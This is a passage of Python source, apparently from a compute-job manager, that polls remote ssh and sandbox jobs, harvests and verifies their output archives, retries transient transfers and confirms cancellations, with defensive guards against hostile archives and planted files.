        The caller publishes ``harvested`` into the workspace afterwards.

        Raises UnsafeArchiveError if the archive is hostile; the caller must
        treat that as a failed harvest, never a partial success — and gets no
        path back, which is why the allocation is cleaned up *here*. For a
        hostile archive (``../escape``) ``safe_extract_tar`` raises after the
        directory exists, and every poll would otherwise leave another
        ``<data>/hpc-staging/job-*`` behind with nothing able to name it.

        ``out.tar.gz`` is opened once, through ``_stage_open`` and not by the
        path ``stage / "out.tar.gz"``: a process the helper left running can
        have replaced that name with a symlink since the helper exited, and
        ``safe_extract_tar`` reads the descriptor this already holds rather
        than reopening the name itself. If this computer cannot open it now,
        the ``OSError`` goes to the caller, and the files can be collected later.
        """
        try:
            fd = _stage_open(stage, "out.tar.gz")
        except FileNotFoundError:
            # No archive at all. Previously this returned an empty list with no
            # error and the caller went on to call the job succeeded.
            return [], None
        except OSError as error:
            if _is_ours(error):
                raise
            raise UnsafeArchiveError(f"archive cannot be opened: {error}") from error
        try:
            harvested = self._host_staging_dir(job_id)
            try:
                safe_extract_tar(fd, harvested)
                return manifest.build_manifest(harvested), harvested
            except BaseException:
                shutil.rmtree(harvested, ignore_errors=True)
                raise
        finally:
            os.close(fd)

    def _stored_terminal_result(
        self, job: dict, *, left_on_remote: bool = True
    ) -> dict | None:
        """Reconstruct a terminal job's result from its recorded evidence.

        A job that has already ended must not be re-harvested: `result()` re-runs
        on every poll, and a re-poll after the remote workdir changed would
        overwrite the original ``artifact_manifest`` / ``integrity_sha256`` /
        reason / ``terminal_at`` with whatever the later poll happened to see.
        The stored row describes the bytes that established the outcome, so a
        re-poll returns it unchanged rather than recomputing it.

        The gate is the *ledger*, never ``job["status"]``. In-memory status is a
        cache of the row, and reading the cache first is what let the byoc path
        re-poll a job the ledger had already closed. ``left_on_remote`` is the
        one transport difference: the ssh workdir survives a harvest, and what a
        sandbox had of the job goes with the next submit.
        """
        if self._store is None:
            return None
        row = self._store.get_compute_job(job["job_id"])
        if row is None or not states.is_terminal(row.get("status")):
            return None
        # A prior terminal writer may have committed the compute row while its
        # admission finish was interrupted. Re-polling is a safe opportunity
        # to complete that receipt-bound transition; unknown admissions remain
        # untouched by _finish_resource.
        self._finish_resource(job["job_id"], terminal_at=row.get("terminal_at"))
        # Memory can lag the ledger — a restart, or another handle's cancel —
        # and every caller of this reports the row, so re-sync it here rather
        # than leaving `_live_count` counting a job that has ended.
        job["status"] = row["status"]
        if row.get("exit_code") is not None:
            job["exit_code"] = row["exit_code"]
        entries = row.get("artifact_manifest") or []
        dest = self._safe_harvest_dest(job["job_id"])
        featured, _missing = manifest.reconcile(entries, row.get("outputs"))
        result = {
            "status": row["status"],
            "exit_code": row.get("exit_code"),
            "output_files": [str(dest / item["path"]) for item in entries],
            "featured_files": [str(dest / rel) for rel in featured],
            "artifact_manifest": entries,
            "integrity_sha256": row.get("integrity_sha256"),
            "left_on_remote": left_on_remote,
            "cached": True,
        }
        if left_on_remote:
            result["remote_workdir"] = row.get("workdir") or job.get("workdir")
        if row.get("reason"):
            result["reason"] = row["reason"]
        if row["status"] in (states.CANCELLED, states.TIMED_OUT):
            # Whoever polls it may not have been the one who stopped it, and which
            # of two clocks did is not in the status.
            if row.get("termination_reason"):
                result["termination_reason"] = row["termination_reason"]
        if not left_on_remote:
            self._say_where_it_is(result, row)
        return result

    def _result_ssh(self, job: dict) -> dict:
        # Already terminal: return the recorded evidence rather than re-harvest
        # and overwrite it. The recorded outcome is authoritative. Asked of the
        # ledger unconditionally, not gated on the in-memory status, because the
        # in-memory copy is the thing that can be stale.
        cached = self._stored_terminal_result(job)
        if cached is not None:
            return cached
        alias, workdir = job["alias"], job["workdir"]
        found = _ssh_job_vars(job.get("pgid"), job.get("pid"), workdir)
        # The answer has a tag and a line of its own, because the account's login
        # script may print to the same stream.
        tag = f"printf '\\n{_SSH_PROBE_TAG} '; "
        probe = f"{tag}{found}{_SSH_LOOK}{_SSH_PROBE}"
        try:
            check = _run_capped(self._ssh_argv(alias, probe), timeout=30)
        except (subprocess.TimeoutExpired, OSError) as e:
            return self._not_asked(
                job, f"status probe failed to run: {_no_ssh_answer(e)}"
            )
        if check.returncode != 0:
            # We never reached the host (network, auth, host down). The job's
            # real state is untouched by our inability to observe it, so this
            # is explicitly not a terminal answer.
            return self._not_asked(
                job,
                "status probe exited "
                f"{check.returncode}: "
                f"{check.stderr.decode('utf-8', 'replace').strip() or 'no stderr'}",
            )
        said = check.stdout.decode("utf-8", "replace")
        answer = _parse_ssh_probe(said)
        if answer[:1] == ["RUNNING"]:
            self._note_no_process(job, found=True)
            self._confirm_started(job, answer[1:])
            return {"status": "running", "job_id": job["job_id"]}
        if answer[1:2] in (["ELSEWHERE"], ["NEVER"]):
            elsewhere = answer[1] == "ELSEWHERE"
            note = _NEVER_SEEN
            if elsewhere:
                note = self._other_machine(job, " ".join(answer[2:]))
            # As in `_note_no_process`, that a stop was not confirmed tells more.
            unconfirmed = (_CANCEL_UNCONFIRMED, _CLOSE_UNCONFIRMED)
            said_before = str(self._recorded(job).get("reason") or "")
            if not said_before.startswith(unconfirmed) and (
                elsewhere or not self._being_submitted(job)
            ):
                self._note_live(job, note)
            return self._ssh_unknown(job, note)
        if answer[:1] == ["NORC"]:
            # The process is gone but left no exit code: OOM-killed, host
            # rebooted, or SIGKILLed. Reporting success here is exactly the
            # false-success this state exists to prevent.
            left = answer[1:2] == ["LEFT"]
            self._confirm_started(job, answer[2:])
            self._note_no_process(job, found=left)
            return self._ssh_unknown(
                job,
                (
                    "the process that writes the job's exit code was not found on the "
                    "host, but others of the job may still be running there; do not "
                    "submit it again while they are"
                    if left
                    else "remote process is no longer alive but wrote no exit code "
                    "(killed, evicted, or the host restarted)"
                ),
            )
        if answer[:1] != ["RC"]:
            # Something else ran in the place of the probe, or nothing did. A
            # login banner, whatever it says, tells nothing about the job.
            return self._not_asked(
                job, f"status probe got no answer, only {said.strip()[:200]!r}"
            )
        rc_text = "".join(answer[1:2])
        timed_out = answer[2:] == ["TIMEOUT"]
        try:
            exit_code = int(rc_text)
        except ValueError:
            # The probe did look, and found no process.
            self._note_no_process(job, found=False)
            return self._ssh_unknown(job, f"unparseable exit code {rc_text!r}")
        # The files can take minutes to arrive, and what a poll could not find
        # out before is known now.
        self._note_no_process(job, found=True)

        # Extract and hash under a host-owned staging dir, never the kernel-
        # writable workspace: a cell could otherwise plant `hpc/<job_id>/<file>`
        # before polling and have `build_manifest` count it as a produced
        # output, so an exit-0 job was marked succeeded with forged bytes.
        staging = self._host_staging_dir(job["job_id"])
        try:
            stay_remote = manifest.remote_patterns(job.get("outputs"))
            harvest_error, oversized, stayed, harvest_transient = self._harvest_ssh(
                alias, workdir, staging, stay_remote
            )
            entries = manifest.build_manifest(staging)
            featured, missing = manifest.reconcile(entries, job.get("outputs"))
            unverified_files = manifest.unverified(entries)
            # The manifest is trusted (built from staging); publish it into the
            # workspace copy `save_artifact` can reach, replacing any planted
            # files. `result()` re-runs on every poll, including re-attaches after
            # a job is already terminal. Only replace the published tree when the
            # harvest *succeeded*: an empty-but-successful harvest legitimately
            # wipes planted files, but a re-poll whose scp/tar transiently failed
            # leaves `staging` empty, and clobbering a previously harvested,
            # verified tree with that would destroy the outputs. Retain the prior
            # tree unless this harvest succeeds.
            dest = self._safe_harvest_dest(job["job_id"])
            if not harvest_error:
                self._publish_harvest(staging, dest)
        finally:
            # Host-owned scratch: a successful publish renames it into `dest`
            # (so this is a no-op), but a skipped or failed publish — including a
            # transient harvest error, now that we retain the prior tree — would
            # otherwise leak one directory under the data dir per poll/reattach,
            # or strand the full harvested tree on a rejected/swapped dest.
            shutil.rmtree(staging, ignore_errors=True)

        if timed_out:
            # The wrapper's own marker, not the exit code. `timeout` reports
            # expiry as 124, but so does any command that chooses to exit 124 —
            # and with no deadline armed at all there is nothing for a walltime
            # kill to have come from, so reading 124 as `timed_out` sent the
            # caller looking for a limit that was never set.
            status = states.TIMED_OUT
        elif exit_code == 0:
            status = states.SUCCEEDED
        else:
            status = states.FAILED

        if harvest_error and harvest_transient:
            # The probe read a real exit code, so the *job* is decided — but the
            # transfer is not, and committing a terminal state now would freeze
            # an empty manifest that the stored-terminal shortcut then returns
            # forever, with the archive and the workdir still on the remote. So
            # nothing terminal is written and the row stays live: the next poll
            # re-probes and re-harvests. The budget below is what stops a
            # permanently broken harvest from staying live indefinitely.
            pending = self._harvest_pending(job, exit_code, harvest_error, workdir)
            if pending is not None:
                return pending
        # Either the harvest succeeded or it failed definitively (or its retry
        # budget is spent), so the retry state has served its purpose.
        job.pop("harvest_retry_since", None)
        job.pop("harvest_retry_attempts", None)
        if harvest_error:
            # The job's own verdict is known and trustworthy; only our copy of
            # its files is incomplete. Keep the verdict, but never claim a
            # clean harvest we did not get.
            status = states.FAILED
        # A promise the harvest cannot account for — either the file never
        # arrived, or it arrived unreadable and so carries no hash. Reporting
        # success over either is the false success the manifest exists for.
        unaccounted = bool(missing or unverified_files)
        if unaccounted and status == states.SUCCEEDED:
            status = states.FAILED
        notes = []
        if missing:
            notes.append(
                f"declared outputs are not among the files that were collected, look "
                f"for them on the host in: {alias}:{workdir} ({', '.join(missing)})"
            )
        if unverified_files:
            notes.append(
                f"harvested but unreadable, so unverifiable: "
                f"{', '.join(unverified_files)}"
            )
        conflict = self._commit_terminal(
            job,
            status,
            event=status,
            event_payload={"exit_code": exit_code},
            exit_code=exit_code,
            terminal_at=_now_ms(),
            reason=_why_unverified(harvest_error, notes),
            termination_reason=(
                states.REASON_OUTPUTS_UNVERIFIED
                if (harvest_error or unaccounted)
                else None
            ),
            artifact_manifest=entries,
            integrity_sha256=manifest.manifest_digest(entries),
        )
        if conflict is not None:
            return self._terminal_conflict_result(
                job,
                status,
                conflict,
                [str(dest / item["path"]) for item in entries],
                entries,
            )
        job["exit_code"] = exit_code
        result = {
            "status": status,
            "exit_code": exit_code,
            "output_files": [str(dest / item["path"]) for item in entries],
            "featured_files": [str(dest / rel) for rel in featured],
            "artifact_manifest": entries,
            "integrity_sha256": manifest.manifest_digest(entries),
            "remote_workdir": workdir,
            # The workdir itself is never deleted by a poll, so the originals
            # are still there — but the declared outputs are now here too.
            "left_on_remote": True,
        }
        left_behind = [
            {"path": rel, "uri": f"{alias}:{workdir}/{rel}", "reason": "threshold"}
            for rel in oversized
        ] + [
            {"path": rel, "uri": f"{alias}:{workdir}/{rel}", "reason": "residency"}
            for rel in stayed
        ]
        if left_behind:
            result["left_on_remote_files"] = left_behind
        if harvest_error:
            result["harvest_error"] = harvest_error
        if missing:
            result["unharvested_outputs"] = missing
        if unverified_files:
            result["unverified_files"] = unverified_files
        return result

    def _harvest_pending(
        self, job: dict, exit_code: int, reason: str, workdir: str
    ) -> dict | None:
        """Hold a decided job open while its harvest is still retryable.

        Returns the non-terminal answer to give the caller, or ``None`` once the
        budget is spent and the caller should record ``failed`` after all.

        The budget is two conditions, both of which must be met before giving
        up: a minimum number of attempts *and* a minimum elapsed wall-clock.
        Attempts alone are the wrong unit — a caller polling every five seconds
        would burn three of them inside a fifteen-second network blip — and
        elapsed time alone lets a single unlucky poll decide. Together they mean
        "we kept asking, for long enough, and it never came back".

        The counters live in memory only. A restart hands the job a fresh budget,
        which errs towards retrying a harvest whose bytes are still on the
        remote; the row stays live either way, so ``reconcile`` keeps surfacing
        it rather than it being silently forgotten.
        """
        now = _now_ms()
        since = int(job.setdefault("harvest_retry_since", now))
        attempts = int(job.get("harvest_retry_attempts", 0)) + 1
        job["harvest_retry_attempts"] = attempts
        elapsed_s = max(0, now - since) / 1000.0
        if (
            attempts >= HARVEST_RETRY_MIN_ATTEMPTS
            and elapsed_s >= HARVEST_RETRY_WINDOW_S
        ):
            self._event(
                job["job_id"],
                "harvest_retry_exhausted",
                {"attempts": attempts, "elapsed_s": round(elapsed_s, 1)},
            )
            return None
        # Bookkeeping, not a state change: the row keeps whichever live state it
        # holds and only gains a reason that `reconcile` and the job history can
        # show.
        self._note_live(job, _HARVEST_PENDING + reason)
        self._event(
            job["job_id"],
            "harvest_retry",
            {"attempt": attempts, "exit_code": exit_code, "reason": reason},
        )
        return {
            "status": "unknown",
            "job_id": job["job_id"],
            "exit_code": exit_code,
            "error_kind": "harvest_pending",
            "reason": reason,
            "remote_workdir": workdir,
            "left_on_remote": True,
            "harvest_retry": {
                "attempts": attempts,
                "elapsed_s": round(elapsed_s, 1),
                "gives_up_after_s": HARVEST_RETRY_WINDOW_S,
            },
            "hint": (
                f"the remote job finished (exit {exit_code}) but its outputs "
                f"could not be transferred: {reason}. The archive and "
                f"{workdir} are still on the host — poll again; this is not a "
                f"verdict on the job and nothing terminal has been recorded"
            ),
        }

    def _ssh_unknown(self, job: dict, reason: str) -> dict:
        """Terminal-shaped answer for a job whose real state we cannot observe.

        `unknown` is deliberately distinct from `failed`: the job may well have
        succeeded. It means *we have no evidence either way*, and the caller
        must reconcile rather than assume. It is never cached onto the job, so
        a later poll can still resolve it.
        """
        return {
            "status": "unknown",
            "job_id": job["job_id"],
            "exit_code": None,
            "error_kind": "unknown_state",
            "reason": reason,
            "remote_workdir": job.get("workdir"),
            "left_on_remote": True,
            "hint": (
                "the remote job's outcome could not be established — inspect "
                f"{job.get('workdir')} on the host before re-submitting, as "
                "the original job may still have run to completion"
            ),
        }

    def _harvest_ssh(
        self,
        alias: str,
        workdir: str,
        dest: Path,
        exclude_patterns: list[str] | None = None,
    ) -> tuple[str | None, list[str], list[str], bool]:
        """Pull the job's whole work directory back.

        Returns ``(error, oversized, stayed, transient)``: an error string or
        None, the relative paths left behind for being over the per-file
        ceiling, the ones left behind because the caller declared
        ``residency: remote``, and whether the error was a *transport* failure
        rather than a verdict about the archive.

        That last flag is not cosmetic. The job's own outcome and our ability to
        copy its files back are separate facts, and collapsing them wrote a
        terminal ``failed`` with an empty manifest whenever a transfer timed out
        or a connection reset — after which the terminal-evidence shortcut
        returned that row forever, though the archive and the work directory
        were still sitting on the remote. A transient error therefore reports
        itself as one, and the caller retries instead of recording a verdict.

        This used to copy ``stdout.log`` and ``stderr.log`` and nothing else,
        while ``submit_job`` accepted an ``outputs`` declaration and the
        bundled skill's worked example declares one. Every declared pattern
        therefore matched nothing, ``reconcile`` reported it missing, and a job
        that had exited 0 having written exactly what it promised was forced to
        ``failed``. The documented submit → poll → harvest path could not
        succeed at all on this transport.

        The archive is built remotely and extracted through the same
        hostile-input-safe extractor the byoc path uses, because the bytes come
        from a machine we do not control either way.
        """
        patterns = list(exclude_patterns or [])
        script = _ssh_harvest_script(workdir, HARVEST_MAX_FILE_BYTES, patterns)
        try:
            proc = _run_capped(self._ssh_argv(alias, script), timeout=300)
        except (subprocess.TimeoutExpired, OSError) as e:
            return (
                f"harvest failed to run on {alias}: {_no_ssh_answer(e)}",
                [],
                [],
                True,
            )
        if proc.returncode != 0:
            # 255 is ssh's own "I never reached the host"; every other code came
            # back *from* the staging script, which means the remote answered
            # and gave its verdict. Only the former is worth retrying.
            said = proc.stderr.decode("utf-8", "replace").strip()
            error = (
                f"harvest staging exited {proc.returncode} on {alias}: "
                f"{said or 'no stderr'}"
            )
            if proc.returncode == 3 and _HARVEST_NO_DIRECTORY in said:
                error = _DIRECTORY_GONE
            return error, [], [], proc.returncode == 255
        marker, oversized, stayed, archive_bytes = _parse_harvest_ack(
            proc.stdout.decode("utf-8", "replace")
        )
        if marker == "empty":
            # The job wrote nothing at all. That is a fact about the job, not a
            # transport failure; `reconcile` decides whether it is acceptable.
            return None, oversized, stayed, False
        if marker != "archive":
            # The script exits 0 only after its answer, so this is not all of what
            # it said, or something else ran in its place. That tells nothing
            # about the job or its files, and the next poll may well get them.
            #
            # ...unless the ack was there and we stopped reading before it. A
            # remote noisy enough to blow the stdout cap does so every time, and
            # someone has to quieten it.
            if proc.stdout_truncated:
                return (
                    (
                        f"harvest acknowledgement was not found within the first "
                        f"{_REMOTE_STDOUT_CAP} bytes of stdout from {alias}; the "
                        f"remote wrote more than that (a login profile or forced "
                        f"command, most likely) and the rest was discarded "
                        f"unread. Quieten the remote's non-interactive shell"
                    ),
                    oversized,
                    stayed,
                    False,
                )
            return (
                f"harvest got no usable answer from {alias}",
                oversized,
                stayed,
                True,
            )
        if archive_bytes is not None and archive_bytes > HARVEST_MAX_ARCHIVE_BYTES:
            # Refuse before scp writes anything: the compressed archive alone
            # would exceed the local disk cap, and safe_extract_tar's limits only
            # apply after the whole thing has already landed.
            self._cleanup_remote_archive(alias, workdir)
            # Definitive: the same archive is what the next poll would find, so
            # retrying only repeats the refusal.
            return (
                f"harvest archive is {archive_bytes} bytes on {alias}, over the "
                f"{HARVEST_MAX_ARCHIVE_BYTES}-byte download cap; refusing to pull "
                f"it. Declare fewer or smaller outputs, or use residency: remote.",
                oversized,
                stayed,
                False,
            )
        with tempfile.TemporaryDirectory(prefix="openai4s-ssh-harvest-") as td:
            local = Path(td) / "harvest.tar.gz"
            try:
                self._fetch_archive_capped(
                    alias, workdir, local, HARVEST_MAX_ARCHIVE_BYTES
                )
            except ComputeError as e:
                # A stalled or reset transfer is `transient`; blowing the cap
                # mid-transfer is `unsafe_archive` and is a verdict, not a blip.
                return str(e), oversized, stayed, e.error_kind == "transient"
            if not local.is_file():
                return (
                    f"harvest archive never arrived from {alias}",
                    oversized,
                    stayed,
                    True,
                )
            try:
                safe_extract_tar(local, dest)
            except UnsafeArchiveError as e:
                # A hostile archive is a fact about the archive.
                return f"harvest archive rejected: {e}", oversized, stayed, False
        self._cleanup_remote_archive(alias, workdir)
        if patterns:
            # The remote `find` is the exclusion that matters, and it is the
            # one that stops the bytes moving. This is the second gate, on the
            # side we control: `find`'s pattern semantics are not identical to
            # fnmatch's on every host, and a stay-remote file that slipped
            # through must not survive on local disk to be listed as an output.
            stayed.extend(_prune_local_matches(dest, patterns))
        return None, oversized, sorted(set(stayed)), False

    def _fetch_archive_capped(
        self,
        alias: str,
        workdir: str,
        local: Path,
        cap: int,
        timeout: float = 300.0,
    ) -> None:
        """Stream the harvest archive with a hard cap on the *transferred* bytes.

        The ack-reported size is a TOCTOU: a detached remote process can enlarge
        or replace the archive after the acknowledgement but before a separate
        scp, so the pre-check would apply to different bytes than the transfer,
        and the download could still exhaust local disk. Reading the archive over
        ``ssh cat`` and stopping the moment the bytes exceed ``cap`` binds the
        limit to exactly what lands on local disk.

        The size that comes with the archive is no limit either. It only says
        where the archive ends, so that nothing the host prints after it is kept
        and an archive that arrived in part is asked for again.
        """
        proc = subprocess.Popen(
            self._ssh_argv(alias, _ssh_archive_script(f"{workdir}/{_HARVEST_ARCHIVE}")),
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        # A blocking `read(n)` gives no wall-clock bound on its own — it waits for
        # n bytes or EOF, so a mid-transfer stall (a half-open connection to a
        # dead remote) would hang forever, and the prior scp path's `timeout=`
        # would not. A watchdog kills the process at the deadline, which unblocks
        # the read with EOF. stderr is drained on its own thread so a chatty
        # remote cannot fill that pipe and back-pressure stdout into a deadlock.
        #
        # Draining is not the same as *keeping*. A forced command or a login
        # profile on the remote can write stderr continuously while `cat` stays
        # under the stdout cap, and retaining every chunk for the whole transfer
        # timeout — then doubling it in `b"".join` — exhausts the daemon's memory
        # while the archive limit reports everything is fine. Only the tail is
        # ever shown, so only the tail is held; the rest is read and dropped.
        stderr_tail = bytearray()
        tail_lock = threading.Lock()
        dropped = [0]

        def _drain_stderr() -> None:
            try:
                if proc.stderr is not None:
                    for part in iter(lambda: proc.stderr.read(65536), b""):
                        with tail_lock:
                            stderr_tail.extend(part)
                            excess = len(stderr_tail) - _STDERR_TAIL_BYTES
                            if excess > 0:
                                del stderr_tail[:excess]
                                dropped[0] += excess
            except Exception:  # noqa: BLE001 - draining is best-effort
                pass

        drainer = threading.Thread(target=_drain_stderr, daemon=True)
        drainer.start()
        timed_out = {"v": False}

        def _watchdog() -> None:
            timed_out["v"] = True
            try:
                proc.kill()
            except Exception:  # noqa: BLE001
                pass

        watchdog = threading.Timer(timeout, _watchdog)
        watchdog.start()
        size: int | None = None
        received = 0
        over = ended = False
        try:
            assert proc.stdout is not None
            size = _read_archive_size(proc.stdout)
            ended = size is None
            with open(local, "wb") as fh:
                while size is not None:
                    chunk = proc.stdout.read(256 * 1024)
                    if not chunk:
                        ended = True
                        break
                    wanted = max(0, size - received)
                    received += len(chunk)
                    if received > cap:
                        over = True
                        break
                    fh.write(chunk[:wanted])
        finally:
            watchdog.cancel()
            if not ended:
                try:
                    proc.kill()
                except Exception:  # noqa: BLE001
                    pass
            try:
                rc = proc.wait(timeout=30)
            except subprocess.TimeoutExpired:
                proc.kill()
                rc = -1
            drainer.join(timeout=5)
            # The join can time out with the drainer still writing, so the tail
            # is copied under the same lock it is appended under.
            with tail_lock:
                stderr = bytes(stderr_tail)
                elided = dropped[0]
            if elided:
                stderr = (
                    f"...({elided} earlier stderr bytes discarded)\n".encode() + stderr
                )
        if over:
            raise ComputeError(
                f"harvest exceeded the {cap}-byte download cap mid-transfer from "
                f"{alias}; aborted before it could exhaust local disk. Declare "
                f"fewer or smaller outputs, or use residency: remote.",
                "unsafe_archive",
            )
        if timed_out["v"]:
            raise ComputeError(
                f"harvest transfer from {alias} exceeded {int(timeout)}s; aborted",
                "transient",
            )
        if rc != 0:
            raise ComputeError(
                f"harvest transfer from {alias} failed: "
                f"{stderr.decode('utf-8', 'replace').strip() or 'no stderr'}",
                "transient",
            )
        if size is None or received < size:
            part = "no archive" if size is None else f"{received} of {size} bytes"
            raise ComputeError(
                f"harvest transfer from {alias} ended early: {part} arrived",
                "transient",
            )

    # Not a `@staticmethod` any more: it builds an ssh argv, and those are
    # built in one place so the shape guard is structural. Both call sites
    # already invoked it through the instance.
    def _cleanup_remote_archive(self, alias: str, workdir: str) -> None:
        """Best effort: the staged tarball doubles the job's remote footprint."""
        try:
            _run_capped(
                self._ssh_argv(alias, f"rm -f {workdir}/{_HARVEST_ARCHIVE}"),
                timeout=30,
            )
        except (subprocess.TimeoutExpired, OSError):
            pass

    # --- cancel / close / ssh command / scp -------------------------------
    def _terminate_ssh_job(self, job: dict) -> _AlreadyOver | None:
        """Stop every process of the job and confirm that none is left.

        Raises on anything short of confirmation. There is no "probably".
        Returns None when the job was stopped, and what it left when there was
        nothing to stop.
        """
        pgid = str(job.get("pgid") or "")
        pid = str(job.get("pid") or "")
        if not (pgid or pid) and self._being_submitted(job):
            raise ComputeError(
                "the job is still being submitted, so there is nothing to stop yet; "
                "stop it again in a minute",
                "receipt_unconfirmed",
                indeterminate=True,
            )
        try:
            proc = _run_capped(
                self._ssh_argv(
                    job["alias"],
                    _ssh_cancel_script(
                        pgid, pid, job.get("workdir") or _ssh_job_dir(job["job_id"])
                    ),
                ),
                timeout=self._CANCEL_TIMEOUT_S,
            )
        except (subprocess.TimeoutExpired, OSError) as e:
            raise _NoAnswer(
                f"cancel could not reach {job['alias']}: {_no_ssh_answer(e)}; the "
                f"remote job may still be running",
                "remote_unreachable",
                indeterminate=True,
            )
        if proc.returncode != 0:
            # A kill we could not deliver is not a cancellation. Claiming one
            # leaves the caller believing the allocation is freed. The script
            # exits non-zero when anything outlived SIGKILL too, so this also
            # covers "signalled but still there". 255 is ssh's own: no answer.
            failure = _NoAnswer if proc.returncode == 255 else ComputeError
            raise failure(
                f"cancel failed on {job['alias']} (exit {proc.returncode}): "
                f"{proc.stderr.decode('utf-8', 'replace').strip() or 'no stderr'}"
                f"; the remote job may still be running",
                "receipt_unconfirmed",
                indeterminate=True,
            )
        try:
            return _parse_ssh_cancel_ack(proc.stdout.decode("utf-8", "replace"))
        except LookupError as e:
            raise _OtherMachine(
                self._other_machine(job, str(e)),
                "receipt_unconfirmed",
                indeterminate=True,
            ) from None
        except ValueError:
            raise _NoAnswer(
                f"cancel got no usable answer from {job['alias']}; the remote job "
                f"may still be running",
                "receipt_unconfirmed",
                indeterminate=True,
            ) from None

    def _being_submitted(self, job: dict) -> bool:
        """Whether the submit of an ssh job without a pid is still under way.

        One gives up after 60 seconds, and its row then says ``unknown``. A row that
        says ``staging`` for longer is from a daemon that ended in the middle of it.
        """
        row = self._recorded(job)
        age_ms = _now_ms() - int(row.get("created_at") or 0)
        return row.get("status") == states.STAGING and age_ms < 120_000

    def _stop_on_host(self, job: dict) -> None:
        """Stop an ssh job, or record how it ended if it was over before.

        Raises unless the host confirms it. But when an earlier poll has read the exit
        code, the job is over whatever the host says now, and all that is missing is
        its files. A host that does not answer any more is a second failure to fetch
        them (see :meth:`_settle`).
        """
        failed_before = self._files_pending(self._recorded(job))
        try:
            over = self._terminate_ssh_job(job)
        except _NoAnswer:
            seen = self._seen_over(job)
            if seen is None or not failed_before:
                raise
            self._settle(job, seen, failed_before, ask_again=False)
            return
        # The host has answered, and a stopped job keeps no note that it did not.
        self._note_no_process(job, found=True)
        if over is not None:
            self._settle(job, over, failed_before)

    def _look_in_sandbox(
        self, pid: str, job: dict, timeout_s: float
    ) -> _AlreadyOver | None:
        """Whether a sandbox job is over, asked before its sandbox is destroyed.

        None means there is nothing to collect here. Raises without an answer.
        """
        if not self._last_in_sandbox(job):
            return None
        sandbox_id = job["sandbox_id"]
        # As a poll does it: an answer of the sandbox is good for all jobs in there.
        before = [dict(self._recorded(job)), *self._on_record_in(pid, sandbox_id)]
        seen = self._ask_sandbox(
            pid,
            "wait",
            {**self._place(job), "poll_seconds": 1, "probe_only": True},
            timeout_s,
        )
        gone = None if seen.get("ready") else seen.get("gone")
        if gone == "stopped":
            raise _OutOfReach(gone, f"sandbox {sandbox_id!r} was stopped")
        self._heard_from(before)
        if seen.get("ready"):
            return _AlreadyOver(seen.get("job_exit_code"), _time_limit(seen))
        # As in `_without_a_job`, but this stop is at work there itself. One of which
        # nobody knows whether it started is for the stop to end.
        ended = gone not in (None, "launch") and self._got_in(self._recorded(job))
        another = self._stops_at(pid, sandbox_id) > 1
        if ended and not another and not self._is_destroyed(pid, sandbox_id):
            return _AlreadyOver(None, gone=gone)
        return None

    def _last_in_sandbox(self, job: dict) -> bool:
        """Whether what a look would find is certain to be this job's."""
        try:
            return self._doubt(job) is None
        except Exception:  # noqa: BLE001 - nobody can tell
            return False

    def _settle(
        self,
        job: dict,
        over: _AlreadyOver,
        failed_before: bool,
        *,
        ask_again: bool = True,
        gives_up: bool = True,
    ) -> None:
        """Record how a job ended that a stop found already over.

        Nothing was cancelled, so the record must not say so. With an exit code
        the job is collected and judged exactly as a poll would do it, size and
        path limits included. Without one it is ``failed`` for want of an
        outcome: nothing shows that it succeeded, or that the stop ended it, and
        a row left live would hold its slot for a job that is not there.

        Files that cannot be brought back leave the row live and raise, once:
        the next poll may well succeed, and destroying a sandbox destroys them.
        The second failure in a row gives them up, so that a job can still be
        stopped when its files can never be collected. ``failed_before`` is what was
        on record when this stop began: of what another one puts there meanwhile,
        nobody has been told. Those in a sandbox go with it and not before. So a stop
        that is to destroy one passes ``gives_up=False``, and this does not raise then.
        """
        job_id, exit_code = job["job_id"], over.exit_code
        if self._split(job["provider"])[0] == "ssh":
            whereabouts = "they are still in its directory on the host"
        else:
            whereabouts = "they go with its sandbox"
        lock = _collect_lock(job_id)
        if not lock.acquire(timeout=self._CANCEL_TIMEOUT_S):
            raise _Busy(
                f"job {job_id!r} had already ended and another request is still "
                f"collecting it; nothing was cancelled",
                states.REASON_CANCEL_UNCONFIRMED,
                indeterminate=True,
            )
        try:
            if states.is_terminal(job.get("status")):
                return
            if exit_code is not None:
                error = (
                    self._collect_ended(job, over, failed_before) if ask_again else ""
                )
                if error is not None and gives_up:
                    self._give_up_files(job, over, whereabouts, error)
                return
            seen = self._seen_over(job)
            if seen is not None:
                self._give_up_files(job, seen, _FILES_GONE)
                return
            self._commit_terminal(
                job,
                states.FAILED,
                event=states.FAILED,
                event_payload={"exit_code": None},
                terminal_at=_now_ms(),
                reason=(
                    _REMOVED_ON_HOST
                    if over.removed
                    else (
                        _NOTHING_LEFT[over.gone]
                        if over.gone in ("sandbox", "directory")
                        else "the job had already ended and left no exit code (it was "
                        "killed, or its host restarted), so its outcome is not known; "
                        f"its files were not collected, {whereabouts}"
                    )
                ),
                termination_reason=states.REASON_NO_EXIT_CODE,
            )
        finally:
            lock.release()

    def _seen_over(self, job: dict) -> _AlreadyOver | None:
        """How a job ended that waits for its files, or None for any other.

        Once these are gone, nobody can read the exit code again. But whoever tried to
        collect them had read it, and left it in the history of the job.
        """
        if not self._files_pending(self._recorded(job)):
            return None
        seen = self._told(job, "harvest_pending") or self._told(job, "harvest_retry")
        if seen.get("exit_code") is None:
            return None
        return _AlreadyOver(seen["exit_code"], seen.get("time_limit") or "")

    def _why_no_files(self, job: dict) -> str:
        """Why the files of a job that is over did not come when that was last tried."""
        try:
            for event in reversed(self._store.compute_job_events(job["job_id"])):
                if event["kind"] in ("harvest_pending", "harvest_retry"):
                    return str(event["payload"]["reason"])
        except Exception:  # noqa: BLE001 - there is a note for that too
            pass
        return _NOBODY_TO_ASK

    def _without_files(
        self, job: dict, over: _AlreadyOver, whereabouts: str, error: str = ""
    ) -> tuple[str, str, str | None]:
        """How the end of a job whose files did not come back goes on record.

        ``error`` is why they did not. By default it is the one that is on record.
        """
        error = error or self._recorded(job)["reason"][len(_HARVEST_PENDING) :]
        return _with_time_limit(
            over.time_limit,
            states.FAILED,
            f"its files could not be collected, {whereabouts}: {error}",
            states.REASON_OUTPUTS_UNVERIFIED,
        )

    def _give_up_files(
        self, job: dict, over: _AlreadyOver, whereabouts: str, error: str = ""
    ) -> dict | None:
        """Record the end of a job whose files did not come back. Returns the row if
        somebody else had recorded another end."""
        status, reason, termination = self._without_files(job, over, whereabouts, error)
        return self._commit_terminal(
            job,
            status,
            event=status,
            event_payload={"exit_code": over.exit_code},
            exit_code=over.exit_code,
            terminal_at=_now_ms(),
